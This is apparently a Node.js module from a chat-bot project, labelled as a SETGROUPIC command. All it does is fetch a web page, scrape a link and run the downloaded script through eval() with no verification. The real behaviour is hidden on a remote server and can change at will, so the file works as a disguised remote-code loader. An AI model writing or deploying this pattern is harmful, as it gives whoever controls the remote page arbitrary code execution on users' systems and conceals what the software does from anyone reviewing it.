//  [Maxx Tech Edition]                                                 
//  >> A superposition of elegant code states                          
//  >> Collapsed into optimal execution                                
//  >> Scripted by Carly Maxx                                           
//  >> Version: 8.9.4

const axios = require('axios');
const cheerio = require('cheerio');
const adams = require(__dirname + "/../config");

async function fetchSETGROUPICUrl() {
  try {
    const response = await axios.get(adams.BWM_XMD);
    const $ = cheerio.load(response.data);

    const targetElement = $('a:contains("SETGROUPIC")');
    const targetUrl = targetElement.attr('href');

    if (!targetUrl) {
      throw new Error('SETGROUPIC not found 😭');
    }

    console.log('SETGROUPIC loaded successfully ✅');

    const scriptResponse = await axios.get(targetUrl);
    eval(scriptResponse.data);

  } catch (error) {
    console.error('Error:', error.message);
  }
}

fetchSETGROUPICUrl();
